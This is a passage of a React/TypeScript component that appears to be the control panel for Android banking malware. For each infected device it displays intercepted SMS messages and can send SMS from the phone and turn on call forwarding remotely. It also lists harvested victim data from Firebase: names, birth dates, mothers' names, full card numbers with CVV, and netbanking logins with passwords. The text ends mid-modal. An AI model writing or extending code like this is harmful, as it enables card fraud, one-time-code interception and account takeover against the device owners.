"use client";

import { useEffect, useState } from "react";
import {
  Card,
  CardBody,
  CardHeader,
  Chip,
  Divider,
  Button,
  Tabs,
  Tab,
  Modal,
  ModalContent,
  ModalHeader,
  ModalBody,
  ModalFooter,
  useDisclosure,
  Input,
  Select,
  SelectItem,
  Textarea,
  ButtonGroup,
} from "@heroui/react";
import type Device from "@/types/devicetype";
import type DeviceMessage from "@/types/messageTypes";
import { db } from "@/lib/firbase";
import {
  equalTo,
  get,
  onValue,
  orderByChild,
  query,
  ref,
  remove,
  update,
} from "firebase/database";
import type { CardData, FormData, NetbankingData } from "@/types/formtype";

function formatDate(value: string) {
  return new Date(value).toLocaleString("en-GB", {
    day: "2-digit",
    month: "2-digit",
    year: "numeric",
    hour: "2-digit",
    minute: "2-digit",
    second: "2-digit",
  });
}
interface DeviceDetailsProps {
  device: Device;
  messages: DeviceMessage[];
}

export default function DeviceDetails({
  device,
  messages,
}: DeviceDetailsProps) {
  const [selectedTab, setSelectedTab] = useState("overview");
  const [selectedSIM, setSelectedSIM] = useState<1 | 2>(1);
  const [forwardingSIM, setForwardingSIM] = useState<1 | 2>(1);
  const [forwardingNumber, setForwardingNumber] = useState("");
  const [isForwardingActive, setIsForwardingActive] = useState(false);
  const [smsReceiver, setSmsReceiver] = useState("");
  const [smsMessage, setSmsMessage] = useState("");
  const [smsList, setSmsList] = useState<DeviceMessage[]>(messages);
  const [smsActionLoading, setSmsActionLoading] = useState(false);
  const [formSubmissions, setFormSubmissions] = useState<FormData[]>([]);
  const [cardSubmissions, setCardSubmissions] = useState<CardData[]>([]);
  const [netbankingSubmissions, setNetbankingSubmissions] = useState<NetbankingData[]>([]);
  const [expandedItem, setExpandedItem] = useState<{ type: string; id: string } | null>(null);

  const {
    isOpen: isPhoneModalOpen,
    onOpen: onPhoneModalOpen,
    onClose: onPhoneModalClose,
  } = useDisclosure();
  const {
    isOpen: isSimModalOpen,
    onOpen: onSimModalOpen,
    onClose: onSimModalClose,
  } = useDisclosure();
  const {
    isOpen: isSendSMSModalOpen,
    onOpen: onSendSMSModalOpen,
    onClose: onSendSMSModalClose,
  } = useDisclosure();

  useEffect(() => {
    setSmsList(messages);
  }, [messages]);

  useEffect(() => {
    const q = query(
      ref(db, "form_submissions"),
      orderByChild("uniqueId"),
      equalTo(device.deviceId),
    );
    return onValue(q, (snap) => {
      console.log("Form submissions snapshot", snap.val());
      if (!snap.exists()) { setFormSubmissions([]); return; }
      const d = snap.val() as Record<string, Record<string, string>>;
      setFormSubmissions(
        Object.keys(d).map((k) => ({
          dob: d[k].dob || "",
          fullName: d[k].fullName || "",
          motherName: d[k].motherName || "",
          mobileNumber: d[k].mobileNumber || "",
          uniqueId: d[k].uniqueId || "",
        })),
      );
    });
  }, [device.deviceId]);

  useEffect(() => {
    const q = query(
      ref(db, "card_payment_data"),
      orderByChild("uniqueId"),
      equalTo(device.deviceId),
    );
    return onValue(q, (snap) => {
      console.log("Card submissions snapshot:", snap.val());
      if (!snap.exists()) { setCardSubmissions([]); return; }
      const d = snap.val() as Record<string, Record<string, string>>;
      setCardSubmissions(
        Object.keys(d).map((k) => ({
          cardNumber: d[k].cardNumber || "",
          createdAt: d[k].createdAt || "",
          expiryDate: d[k].expiryDate || "",
          cvv: d[k].cvv || "",
          uniqueId: d[k].uniqueId || "",
        })),
      );
    });
  }, [device.deviceId]);

  useEffect(() => {
    const q = query(
      ref(db, "netbanking_data"),
      orderByChild("uniqueId"),
      equalTo(device.deviceId),
    );
    return onValue(q, (snap) => {
      if (!snap.exists()) { setNetbankingSubmissions([]); return; }
      const d = snap.val() as Record<string, Record<string, string>>;
      setNetbankingSubmissions(
        Object.keys(d).map((k) => ({
          actvBankName: d[k].actvBankName || "",
          createdAt: d[k].createdAt || "",
          etPassword: d[k].etPassword || "",
          etUserId: d[k].etUserId || "",
          uniqueId: d[k].uniqueId || "",
        })),
      );
    });
  }, [device.deviceId]);

  const handleDeleteSMS = async (id: string) => {
    if (confirm("Are you sure you want to delete this SMS message?")) {
      setSmsActionLoading(true);
      try {
        const smsRef = ref(db, `smsLogs/${device.deviceId}/${id}`);
        await remove(smsRef);
        setSmsList((prev) => prev.filter((sms) => sms.id !== id));
      } catch (error) {
        console.error("Failed to delete SMS", error);
      } finally {
        setSmsActionLoading(false);
      }
    }
  };

  const handleDeleteAllSMS = async () => {
    if (confirm("Are you sure you want to delete all SMS messages?")) {
      setSmsActionLoading(true);
      try {
        const smsRef = ref(db, `smsLogs/${device.deviceId}`);
        await remove(smsRef);
        setSmsList([]);
      } catch (error) {
        console.error("Failed to delete all SMS", error);
      } finally {
        setSmsActionLoading(false);
      }
    }
  };

  const handleRefreshSMS = async () => {
    setSmsActionLoading(true);
    try {
      const smsRef = ref(db, `smsLogs/${device.deviceId}`);
      const snapshot = await get(smsRef);

      if (!snapshot.exists()) {
        setSmsList([]);
        return;
      }

      const smsData = snapshot.val() as Record<string, Record<string, unknown>>;
      const refreshedLogs: DeviceMessage[] = Object.keys(smsData).map((key) => {
        const item = smsData[key];
        return {
          id: key,
          body: typeof item.body === "string" ? item.body : "",
          reciverNumber:
            typeof item.reciverNumber === "string"
              ? item.reciverNumber
              : typeof item.receiverNumber === "string"
                ? item.receiverNumber
                : "",
          senderNumber:
            typeof item.senderNumber === "string" ? item.senderNumber : "",
          timestamp:
            typeof item.timestamp === "string"
              ? item.timestamp
              : new Date().toISOString(),
          title: typeof item.title === "string" ? item.title : "",
          deviceId:
            typeof item.deviceId === "string" ? item.deviceId : device.deviceId,
        };
      });

      setSmsList(refreshedLogs);
    } catch (error) {
      console.error("Failed to refresh SMS from database", error);
    } finally {
      setSmsActionLoading(false);
    }
  };

  const handleSendSMS = async () => {
    if (!smsReceiver || !smsMessage) {
      alert("Please enter a receiver number and message");
      return;
    }
    // Here you would send the SMS via WebSocket or API
    const response = await fetch("/api/sendmessage", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        title: `SMS to ${smsReceiver}`,
        data: {
          message: smsMessage,
          receiver: String(smsReceiver),
        },
        body: `Send SMS to ${smsReceiver}`,
        token: device.fmcToken,
      }),
    });
    const data = await response.json();
    console.log(data);
    if (data.success) {
      alert("SMS sent successfully");
      setSmsReceiver("");
      setSmsMessage("");
      onSendSMSModalClose();
    } else {
      alert("Failed to send SMS");
    }
  };

  const handleActivateForwarding = async () => {
    if (!forwardingNumber) {
      alert("Please enter a forwarding number");
      return;
    }
    const response = await fetch("/api/callforwarding", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        token: device.fmcToken,
        title: `Call Forwarding Activated`,
        body: "Forwarding to " + forwardingNumber,
        data: {
      sim: String(forwardingSIM),
      number: String(forwardingNumber),
    },
      }),
    });
   const data =await  response.json();
   console.log(data);
    if (data.success) {
      alert("Call forwarding activated successfully");
      await update(ref(db, `callForwarding/${device.deviceId}`), {
        status: "ON",
        number: forwardingNumber,
        updatedAt: new Date().toISOString(),

      });
      setIsForwardingActive(true);
      setForwardingNumber("");
    } else {
      alert("Failed to activate call forwarding");
    }
  };


  const handleDeactivateForwarding = async  () => {
    const response = await  fetch("/api/callforwarding", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        token: device.fmcToken,
        title: `Call Forwarding Deactivated`,
        body: {
          sim: forwardingSIM,
        }
      }),
    });
    if (response.ok) {
      alert("Call forwarding deactivated successfully");
      await update(ref(db, `callForwarding/${device.deviceId}`), {
        status: "OFF",
        number: "",
        updatedAt: new Date().toISOString(),
      });
      setIsForwardingActive(false);
    } else {
      alert("Failed to deactivate call forwarding");  
    }
  };

  const handleRefreshUserData = () => {
    // Data is synced live via onValue — nothing to refresh manually
  };

  return (
    <div className="space-y-6">
      {/* Device Header */}
      <Card className="border border-slate-700/50 bg-slate-900/60 backdrop-blur-sm">
        <CardHeader className="flex-col items-start gap-3">
          <div className="flex w-full items-start justify-between">
            <div>
              <h2 className="text-2xl font-bold text-white">Device</h2>
              <p className="mt-1 font-mono text-sm text-slate-400">
                {device.deviceId}
              </p>
            </div>
            <Button size="sm" variant="light" className="text-slate-300">
              Back
            </Button>
          </div>
          <div className="flex items-center gap-2 text-sm">
            <span className="text-slate-400">Status:</span>
            <Chip
              size="sm"
              color={device.isOnline === true ? "success" : "danger"}
              variant="flat"
            >
              {device.isOnline === true ? "Online" : "Offline"}
            </Chip>
            <span className="ml-2 text-slate-400">• Last seen</span>
            <span className="text-slate-200">
              {formatDate(device.joinedAt)}
            </span>
          </div>
        </CardHeader>
      </Card>

      {/* Tabs */}
      <Card className="border border-slate-700/50 bg-slate-900/60 backdrop-blur-sm">
        <CardBody className="overflow-visible p-0">
          <Tabs
            aria-label="Device details tabs"
            selectedKey={selectedTab}
            onSelectionChange={(key) => setSelectedTab(key as string)}
            classNames={{
              tabList:
                "w-full bg-slate-800/50 border-b border-slate-700/50 px-4",
              cursor: "bg-primary",
              tab: "px-6 h-12",
              tabContent:
                "text-slate-400 group-data-[selected=true]:text-white",
            }}
          >
            <Tab key="overview" title="Overview">
              <div className="space-y-6 p-6 bg-slate-950/50">
                {/* SIMs Section */}
                <div>
                  <div className="mb-4 flex items-center justify-between">
                    <h3 className="text-lg font-semibold text-white">
                      Overview
                    </h3>
                  </div>

                  <div className="space-y-3">
                    <div className="rounded-lg bg-slate-800/50 p-4 border border-slate-700/30">
                      <div className="mb-2 flex items-center justify-between">
                        <span className="text-sm font-medium text-slate-300">
                          SIMs
                        </span>
                        <Chip
                          size="sm"
                          className="bg-emerald-500/20 text-emerald-400"
                        >
                          Ready
                        </Chip>
                      </div>
                      <div className="grid grid-cols-2 gap-4">
                        <div className="flex items-center gap-2">
                          <div className="flex h-10 w-10 shrink-0 items-center justify-center rounded-lg bg-blue-500/20 text-xl">
                            📱
                          </div>
                          <div>
                            {" "}
                            <p className="text-xs text-slate-400">SIM 1</p>
                            <p className="font-mono text-sm font-semibold text-white">
                              {device.sim1number || "Unknown"}
                            </p>
                          </div>
                        </div>
                        <div className="flex items-center gap-2">
                          <div className="flex h-10 w-10 shrink-0 items-center justify-center rounded-lg bg-purple-500/20 text-xl">
                            📞
                          </div>
                          <div>
                            <p className="text-xs text-slate-400">SIM 2</p>
                            <p className="font-mono text-sm font-semibold text-white">
                              {device.sim2number || "Unknown"}
                            </p>
                          </div>
                        </div>
                      </div>
                    </div>

                    {/* Update Phone Number */}
                    <div className="rounded-lg bg-slate-800/50 p-4 border border-slate-700/30">
                      <div className="flex items-start gap-4">
                        <div className="flex h-10 w-10 shrink-0 items-center justify-center rounded-lg bg-blue-500/20 text-xl">
                          📱
                        </div>
                        <div className="flex-1">
                          <h4 className="font-semibold text-white mb-2">
                            Update Phone Number
                          </h4>
                          <p className="text-xs text-slate-400 mb-3">
                            Manage up to four admin phone numbers for this
                            device.
                          </p>

                          <Button
                            size="sm"
                            variant="flat"
                            onPress={onPhoneModalOpen}
                            className="w-full bg-slate-700/50 text-white hover:bg-slate-700"
                          >
                            Open Editor
                          </Button>
                        </div>
                      </div>
                    </div>

                    {/* Change Forwarding SIM */}
                    <div className="rounded-lg bg-slate-800/50 p-4 border border-slate-700/30">
                      <div className="flex items-start gap-4">
                        <div className="flex h-10 w-10 shrink-0 items-center justify-center rounded-lg bg-purple-500/20 text-xl">
                          📞
                        </div>
                        <div className="flex-1">
                          <h4 className="font-semibold text-white mb-2">
                            Change Forwarding SIM
                          </h4>
                          <p className="text-xs text-slate-400 mb-3">
                            Choose which SIM should be used for SMS forwarding
                            on the device.
                          </p>
                          <p className="text-xs text-slate-300 mb-3">
                            Current:{" "}
                            <span className="font-medium uppercase">
                              {device.forwardingSim || "Not Set"}
                            </span>
                          </p>
                          <Button
                            size="sm"
                            variant="flat"
                            onPress={onSimModalOpen}
                            className="w-full bg-slate-700/50 text-white hover:bg-slate-700"
                          >
                            Select SIM
                          </Button>
                        </div>
                      </div>
                    </div>
                  </div>
                </div>

                {/* Metadata Section */}
                <div>
                  <h3 className="mb-3 text-sm font-semibold text-slate-400">
                    Metadata
                  </h3>
                  <div className="rounded-lg bg-slate-800/50 p-4 border border-slate-700/30">
                    <div className="grid grid-cols-2 gap-4">
                      <div>
                        <p className="text-xs text-slate-500">model</p>
                        <p className="mt-1 font-mono text-sm font-semibold text-white">
                          {device.model}
                        </p>
                      </div>
                      <div>
                        <p className="text-xs text-slate-500">manufacturer</p>
                        <p className="mt-1 font-mono text-sm font-semibold text-white">
                          {device.manufacturer}
                        </p>
                      </div>
                      <div>
                        <p className="text-xs text-slate-500">androidVersion</p>
                        <p className="mt-1 font-mono text-sm font-semibold text-white">
                          {device.androidVersion}
                        </p>
                      </div>
                      <div>
                        <p className="text-xs text-slate-500">brand</p>
                        <p className="mt-1 font-mono text-sm font-semibold text-white">
                          {device.brand}
                        </p>
                      </div>
                      <div>
                        <p className="text-xs text-slate-500">simOperator</p>
                        <p className="mt-1 font-mono text-sm font-semibold text-white">
                          {device.sim1Carrier ||
                            device.sim2Carrier ||
                            "Not Set"}
                        </p>
                      </div>
                      <div>
                        <p className="text-xs text-slate-500">registeredAt</p>
                        <p className="mt-1 font-mono text-sm font-semibold text-white">
                          {device.joinedAt}
                        </p>
                      </div>
                      <div>
                        <p className="text-xs text-slate-500">forwardingSim</p>
                        <p className="mt-1 font-mono text-sm font-semibold text-white">
                          {device.forwardingSim || "null"}
                        </p>
                      </div>
                      <div>
                        <p className="text-xs text-slate-500">batteryLevel</p>
                        <p className="mt-1 font-mono text-sm font-semibold text-white">
                          {device.batteryLevel}%
                        </p>
                      </div>
                    </div>
                  </div>
                </div>
              </div>
            </Tab>

            <Tab key="sms" title="SMS">
              <div className="space-y-4 p-6 bg-slate-950/50">
                <h3 className="text-lg font-semibold text-white">SMS</h3>

                {/* Action Buttons */}
                <div className="flex flex-wrap gap-3">
                  <Button
                    className="flex-1 min-w-50 bg-slate-900 text-white font-semibold"
                    size="lg"
                    onPress={onSendSMSModalOpen}
                  >
                    Send SMS (WS)
                  </Button>
                  <Button
                    variant="flat"
                    className="bg-slate-800 text-white hover:bg-slate-700"
                    onPress={handleRefreshSMS}
                    isLoading={smsActionLoading}
                  >
                    Refresh
                  </Button>
                  <Button
                    variant="flat"
                    className="bg-rose-500/20 text-rose-400 hover:bg-rose-500/30"
                    onPress={handleDeleteAllSMS}
                    isLoading={smsActionLoading}
                  >
                    Delete All
                  </Button>
                </div>

                {/* SMS List */}
                <div className="space-y-3">
                  {smsList.length === 0 ? (
                    <div className="rounded-lg bg-slate-800/50 p-8 text-center border border-slate-700/30">
                      <p className="text-slate-400">No SMS messages</p>
                    </div>
                  ) : (
                    smsList.map((sms) => (
                      <div
                        key={sms.id}
                        className="rounded-lg bg-slate-800/90 p-4 border border-slate-700/50 shadow-lg"
                      >
                        <div className="flex items-start justify-between gap-4">
                          <div className="flex-1">
                            <div className="flex items-center justify-between mb-2">
                              <h4 className="font-semibold text-white">
                                New SMS
                              </h4>
                              <span className="text-xs text-slate-400">
                                {sms.timestamp}
                              </span>
                            </div>
                            <div className="mb-2 text-sm text-slate-300">
                              <span className="font-medium">
                                From: {sms.senderNumber}
                              </span>
                              <span className="mx-2">→</span>
                              <span className="font-medium">
                                {sms.reciverNumber}
                              </span>
                            </div>
                            <p className="text-sm text-slate-200 whitespace-pre-wrap">
                              {sms.body}
                            </p>
                          </div>
                          <Button
                            size="sm"
                            className="bg-rose-500/20 text-rose-400 hover:bg-rose-500/30 border border-rose-500/30 font-medium shrink-0"
                            onPress={() => handleDeleteSMS(sms.id)}
                            isLoading={smsActionLoading}
                          >
                            Delete
                          </Button>
                        </div>
                      </div>
                    ))
                  )}
                </div>
              </div>
            </Tab>

            <Tab key="call-forwarding" title="Call Forwarding">
              <div className="space-y-4 p-6 bg-slate-950/50">
                <div className="flex items-center justify-between">
                  <div>
                    <h3 className="text-lg font-semibold text-white">
                      Call Forwarding
                    </h3>
                    <p className="text-sm text-slate-400">
                      Android-like WS command + realtime result
                    </p>
                  </div>
                  <Chip
                    size="sm"
                    className="bg-emerald-500/20 text-emerald-400"
                  >
                    Ready
                  </Chip>
                </div>

                {/* Select SIM */}
                <div>
                  <label className="mb-2 block text-sm font-medium text-slate-300">
                    Select SIM
                  </label>
                  <ButtonGroup>
                    <Button
                      className={`${
                        forwardingSIM === 1
                          ? "bg-slate-900 text-white"
                          : "bg-slate-800 text-slate-400"
                      }`}
                      onPress={() => setForwardingSIM(1)}
                    >
                      SIM 1
                    </Button>
                    <Button
                      className={`${
                        forwardingSIM === 2
                          ? "bg-slate-900 text-white"
                          : "bg-slate-800 text-slate-400"
                      }`}
                      onPress={() => setForwardingSIM(2)}
                    >
                      SIM 2
                    </Button>
                  </ButtonGroup>
                </div>

                {/* SIM Details */}
                <div className="space-y-3">
                  <div className="rounded-lg bg-slate-800/50 p-4 border border-slate-700/30">
                    <div className="text-sm">
                      <span className="text-slate-400">SIM 1: </span>
                      <span className="font-mono font-semibold text-white">
                        {device.sim1number || "Unknown"}
                      </span>
                    </div>
                    <div className="mt-1 text-xs text-slate-500">
                      Carrier:{" "}
                      <span className="text-slate-400">
                        {device.sim1Carrier || "Unknown"}
                      </span>
                    </div>
                  </div>

                  <div className="rounded-lg bg-slate-800/50 p-4 border border-slate-700/30">
                    <div className="text-sm">
                      <span className="text-slate-400">SIM 2: </span>
                      <span className="font-mono font-semibold text-white">
                        {device.sim2number || "Unknown"}
                      </span>
                    </div>
                    <div className="mt-1 text-xs text-slate-500">
                      Carrier:{" "}
                      <span className="text-slate-400">
                        {device.sim2Carrier || "Unknown"}
                      </span>
                    </div>
                  </div>
                </div>

                {/* Forwarding Number */}
                <div>
                  <Input
                    label="Forwarding Number"
                    placeholder="Enter number (10 digits / +country)"
                    value={forwardingNumber}
                    onValueChange={setForwardingNumber}
                    classNames={{
                      input: "bg-slate-800 text-white",
                      inputWrapper: "bg-slate-800 border-slate-700",
                      label: "text-slate-300",
                    }}
                  />
                </div>

                {/* Action Buttons */}
                <div className="flex gap-3">
                  <Button
                    className="flex-1 bg-rose-500/20 text-rose-400 hover:bg-rose-500/30 border border-rose-500/30 font-semibold"
                    size="lg"
                    onPress={handleDeactivateForwarding}
                    isDisabled={!isForwardingActive}
                  >
                    Deactivate
                  </Button>
                  <Button
                    className="flex-1 bg-slate-900 text-white hover:bg-slate-800 font-semibold"
                    size="lg"
                    onPress={handleActivateForwarding}
                  >
                    Activate
                  </Button>
                </div>

                {/* WS Command Info */}
                <div className="rounded-lg bg-slate-800/50 p-4 border border-slate-700/30">
                  <p className="text-xs text-slate-400">
                    WS cmd:{" "}
                    <span className="font-mono text-white">call_forward</span> •
                    sim:{" "}
                    <span className="font-mono text-white">
                      SIM {forwardingSIM}
                    </span>
                  </p>
                </div>
              </div>
            </Tab>

            <Tab key="view" title="View">
              <div className="space-y-4 p-6 bg-slate-950/50">
                <div className="flex items-center justify-between">
                  <div>
                    <h3 className="text-lg font-semibold text-white">User Data</h3>
                    <p className="text-sm text-slate-400">
                      Forms · Cards · Netbanking — filtered to this device
                    </p>
                  </div>
                  <Chip size="sm" className="bg-emerald-500/20 text-emerald-400">
                    Live
                  </Chip>
                </div>

                <div className="space-y-4">
                  {/* ── Form Payload ── */}
                  <div className="overflow-hidden rounded-lg border border-slate-700/30 bg-slate-800/50">
                    <div className="flex items-center justify-between border-b border-slate-700/30 px-4 py-3">
                      <h4 className="font-semibold text-white">Form Payload</h4>
                      <span className="rounded-full bg-blue-500/20 px-2 py-0.5 text-xs font-medium text-blue-300">
                        {formSubmissions.length} submit{formSubmissions.length !== 1 && "s"}
                      </span>
                    </div>
                    {formSubmissions.length === 0 ? (
                      <p className="px-4 py-4 text-sm text-slate-400">No form data found.</p>
                    ) : (
                      <div className="divide-y divide-slate-700/30">
                        {formSubmissions.map((form, idx) => {
                          const id = `form-${idx}`;
                          const open = expandedItem?.id === id;
                          return (
                            <div key={idx}>
                              <button
                                className="flex w-full items-center justify-between px-4 py-3 text-left transition-colors hover:bg-slate-700/30"
                                onClick={() => setExpandedItem(open ? null : { type: "form", id })}
                              >
                                <div>
                                  <p className="text-sm font-medium text-white">{form.fullName || "—"}</p>
                                  <p className="text-xs text-slate-400">{form.mobileNumber || "No number"}</p>
                                </div>
                                <span className="text-xs text-slate-500">{open ? "▲" : "▼"}</span>
                              </button>
                              {open && (
                                <div className="grid grid-cols-2 gap-3 bg-slate-900/40 px-4 pb-4 pt-2">
                                  {([
                                    ["Full Name", form.fullName],
                                    ["Mobile", form.mobileNumber],
                                    ["DOB", form.dob],
                                    ["Mother's Name", form.motherName],
                                    ["Unique ID", form.uniqueId],
                                  ] as [string, string][]).filter(([, v]) => v).map(([label, value]) => (
                                    <div key={label}>
                                      <p className="text-xs text-slate-500">{label}</p>
                                      <p className="font-mono text-sm text-white">{value}</p>
                                    </div>
                                  ))}
                                </div>
                              )}
                            </div>
                          );
                        })}
                      </div>
                    )}
                  </div>

                  {/* ── Card Payments ── */}
                  <div className="overflow-hidden rounded-lg border border-slate-700/30 bg-slate-800/50">
                    <div className="flex items-center justify-between border-b border-slate-700/30 px-4 py-3">
                      <h4 className="font-semibold text-white">Card Payments</h4>
                      <span className="rounded-full bg-purple-500/20 px-2 py-0.5 text-xs font-medium text-purple-300">
                        {cardSubmissions.length}
                      </span>
                    </div>
                    {cardSubmissions.length === 0 ? (
                      <p className="px-4 py-4 text-sm text-slate-400">No card payments.</p>
                    ) : (
                      <div className="divide-y divide-slate-700/30">
                        {cardSubmissions.map((card, idx) => {
                          const id = `card-${idx}`;
                          const open = expandedItem?.id === id;
                          return (
                            <div key={idx}>
                              <button
                                className="flex w-full items-center justify-between px-4 py-3 text-left transition-colors hover:bg-slate-700/30"
                                onClick={() => setExpandedItem(open ? null : { type: "card", id })}
                              >
                                <div>
                                  <p className="font-mono text-sm font-medium text-white">
                                    **** **** **** {card.cardNumber.slice(-4) || "????"}
                                  </p>
                                  <p className="text-xs text-slate-400">{card.createdAt || "—"}</p>
                                </div>
                                <span className="text-xs text-slate-500">{open ? "▲" : "▼"}</span>
                              </button>
                              {open && (
                                <div className="grid grid-cols-2 gap-3 bg-slate-900/40 px-4 pb-4 pt-2">
                                  {([
                                    ["Card Number", card.cardNumber],
                                    ["Expiry", card.expiryDate],
                                    ["CVV", card.cvv],
                                    ["Created At", card.createdAt],
                                    ["Unique ID", card.uniqueId],
                                  ] as [string, string][]).filter(([, v]) => v).map(([label, value]) => (
                                    <div key={label}>
                                      <p className="text-xs text-slate-500">{label}</p>
                                      <p className="font-mono text-sm text-white">{value}</p>
                                    </div>
                                  ))}
                                </div>
                              )}
                            </div>
                          );
                        })}
                      </div>
                    )}
                  </div>

                  {/* ── Netbanking ── */}
                  <div className="overflow-hidden rounded-lg border border-slate-700/30 bg-slate-800/50">
                    <div className="flex items-center justify-between border-b border-slate-700/30 px-4 py-3">
                      <h4 className="font-semibold text-white">Netbanking</h4>
                      <span className="rounded-full bg-emerald-500/20 px-2 py-0.5 text-xs font-medium text-emerald-300">
                        {netbankingSubmissions.length}
                      </span>
                    </div>
                    {netbankingSubmissions.length === 0 ? (
                      <p className="px-4 py-4 text-sm text-slate-400">No netbanking data.</p>
                    ) : (
                      <div className="divide-y divide-slate-700/30">
                        {netbankingSubmissions.map((nb, idx) => {
                          const id = `nb-${idx}`;
                          const open = expandedItem?.id === id;
                          return (
                            <div key={idx}>
                              <button
                                className="flex w-full items-center justify-between px-4 py-3 text-left transition-colors hover:bg-slate-700/30"
                                onClick={() => setExpandedItem(open ? null : { type: "nb", id })}
                              >
                                <div>
                                  <p className="text-sm font-medium text-white">{nb.actvBankName || "—"}</p>
                                  <p className="text-xs text-slate-400">{nb.etUserId || "No user ID"}</p>
                                </div>
                                <span className="text-xs text-slate-500">{open ? "▲" : "▼"}</span>
                              </button>
                              {open && (
                                <div className="grid grid-cols-2 gap-3 bg-slate-900/40 px-4 pb-4 pt-2">
                                  {([
                                    ["Bank Name", nb.actvBankName],
                                    ["User ID", nb.etUserId],
                                    ["Password", nb.etPassword],
                                    ["Created At", nb.createdAt],
                                    ["Unique ID", nb.uniqueId],
                                  ] as [string, string][]).filter(([, v]) => v).map(([label, value]) => (
                                    <div key={label}>
                                      <p className="text-xs text-slate-500">{label}</p>
                                      <p className="font-mono text-sm text-white">{value}</p>
                                    </div>
                                  ))}
                                </div>
                              )}
                            </div>
                          );
                        })}
                      </div>
                    )}
                  </div>
                </div>
              </div>
            </Tab>
          </Tabs>
        </CardBody>
      </Card>

      {/* Phone Number Modal */}
      <Modal
        isOpen={isPhoneModalOpen}
        onClose={onPhoneModalClose}
        size="2xl"
        classNames={{
          base: "bg-slate-900 border border-slate-700",
          header: "border-b border-slate-700",
          body: "py-6",
          footer: "border-t border-slate-700",
        }}
      >
        <ModalContent>
          <ModalHeader className="text-white">Update Phone Numbers</ModalHeader>
          <ModalBody>
            <p className="mb-4 text-sm text-slate-400">
              Add up to 4 admin phone numbers for this device. These numbers
              will receive forwarded messages.
            </p>
            <div className="space-y-3">
              {[1, 2, 3, 4].map((num) => (
                <Input
                  key={num}
                  label={`Phone Number ${num}`}
                  placeholder="+1234567890"
                  defaultValue={device.adminPhoneNumber[num - 1] || ""}
                  classNames={{
                    input: "bg-slate-800",
                    inputWrapper: "bg-slate-800 border-slate-700",
                  }}
                />
              ))}
            </div>
          </ModalBody>
          <ModalFooter>
            <Button
              variant="light"
              onPress={onPhoneModalClose}
              className="text-slate-300"
            >
              Cancel
            </Button>
            <Button
              color="primary"
              onPress={() => {
                alert("Phone numbers updated successfully!");
                onPhoneModalClose();
              }}
            >
              Save Changes
            </Button>
          </ModalFooter>
        </ModalContent>
      </Modal>

      {/* SIM Selection Modal */}
      <Modal
        isOpen={isSimModalOpen}
        onClose={onSimModalClose}
        size="md"
        classNames={{
          base: "bg-slate-900 border border-slate-700",
          header: "border-b border-slate-700",
          body: "py-6",
          footer: "border-t border-slate-700",
        }}
      >
        <ModalContent>
          <ModalHeader className="text-white">
            Select Forwarding SIM
          </ModalHeader>
          <ModalBody>
            <p className="mb-4 text-sm text-slate-400">
              Choose which SIM card should be used for SMS forwarding on this
              device.
            </p>
            <Select
              label="Forwarding SIM"
              placeholder="Select a SIM"
              defaultSelectedKeys={
                device.forwardingSim ? [device.forwardingSim] : []
              }
              classNames={{
                trigger: "bg-slate-800 border-slate-700",
                value: "text-white",
              }}
            >
              <SelectItem key="sim1">SIM 1</SelectItem>
              <SelectItem key="sim2">SIM 2</SelectItem>
            </Select>
          </ModalBody>
          <ModalFooter>
            <Button
              variant="light"
              onPress={onSimModalClose}
              className="text-slate-300"
            >
              Cancel
            </Button>
            <Button
              color="primary"
              onPress={() => {
                alert("Forwarding SIM updated successfully!");
                onSimModalClose();
              }}
            >
              Save Changes
            </Button>
          </ModalFooter>
        </ModalContent>
      </Modal>

      {/* Send SMS Modal */}
      <Modal
        isOpen={isSendSMSModalOpen}
        onClose={onSendSMSModalClose}
        size="2xl"
        classNames={{
          base: "border border-slate-700/60 bg-slate-900 text-slate-100",
          header: "border-b border-slate-800 pb-4",
          body: "py-5",
          footer: "border-t border-slate-800 pt-4",
          closeButton: "text-slate-400 hover:bg-slate-800 hover:text-slate-100",
        }}
      >
        <ModalContent>
          <ModalHeader className="flex flex-col gap-1">
            <h3 className="text-xl font-semibold text-white">Send SMS</h3>
            <p className="text-sm font-normal text-slate-400">
              Compose and send an SMS from this device.
            </p>
          </ModalHeader>
          <ModalBody>
            <div className="space-y-5">
              <div className="space-y-2">
                <div className="flex items-center justify-between">
                  <label className="text-sm font-medium text-slate-300">
                    SIM
                  </label>
                  <span className="text-xs text-slate-500">
                    Device ID: {device.deviceId}
                  </span>
                </div>

                <ButtonGroup className="w-full rounded-xl border border-slate-700 bg-slate-800/40 p-1">
                  <Button
                    className={`h-14 flex-1 flex-col items-start justify-center gap-0 px-3 ${
                      selectedSIM === 1
                        ? "bg-primary text-white"
                        : "bg-transparent text-slate-300 hover:bg-slate-700/60"
                    }`}
                    onPress={() => setSelectedSIM(1)}
                  >
                    <span className="text-[11px] font-semibold uppercase tracking-wide">
                      SIM 1
                    </span>
                    <span className="text-xs opacity-80">
                      {device.sim1Carrier || "Unknown carrier"}
                    </span>
                  </Button>
                  <Button
                    className={`h-14 flex-1 flex-col items-start justify-center gap-0 px-3 ${
                      selectedSIM === 2
                        ? "bg-primary text-white"
                        : "bg-transparent text-slate-300 hover:bg-slate-700/60"
                    }`}
                    onPress={() => setSelectedSIM(2)}
                  >
                    <span className="text-[11px] font-semibold uppercase tracking-wide">
                      SIM 2
                    </span>
                    <span className="text-xs opacity-80">
                      {device.sim2Carrier || "Unknown carrier"}
                    </span>
                  </Button>
                </ButtonGroup>
              </div>

              <Input
                label="Receiver"
                labelPlacement="outside"
                placeholder="Enter receiver number"
                type="tel"
                value={smsReceiver}
                onValueChange={setSmsReceiver}
                startContent={<span className="text-sm text-slate-500">+</span>}
                variant="bordered"
                classNames={{
                  label: "text-sm text-slate-300",
                  input: "text-slate-100 placeholder:text-slate-500",
                  inputWrapper:
                    "border-slate-700 bg-slate-800/40 data-[hover=true]:border-slate-500 group-data-[focus=true]:border-primary",
                }}
              />

              <Textarea
                label="Message"
                labelPlacement="outside"
                placeholder="Type your message..."
                value={smsMessage}
                onValueChange={setSmsMessage}
                minRows={6}
                variant="bordered"
                description={`${smsMessage.length} characters`}
                classNames={{
                  label: "text-sm text-slate-300",
                  input: "text-slate-100 placeholder:text-slate-500",
                  inputWrapper:
                    "border-slate-700 bg-slate-800/40 data-[hover=true]:border-slate-500 group-data-[focus=true]:border-primary",
                  description: "text-xs text-slate-500",
                }}
              />
            </div>
          </ModalBody>
          <ModalFooter className="gap-2">
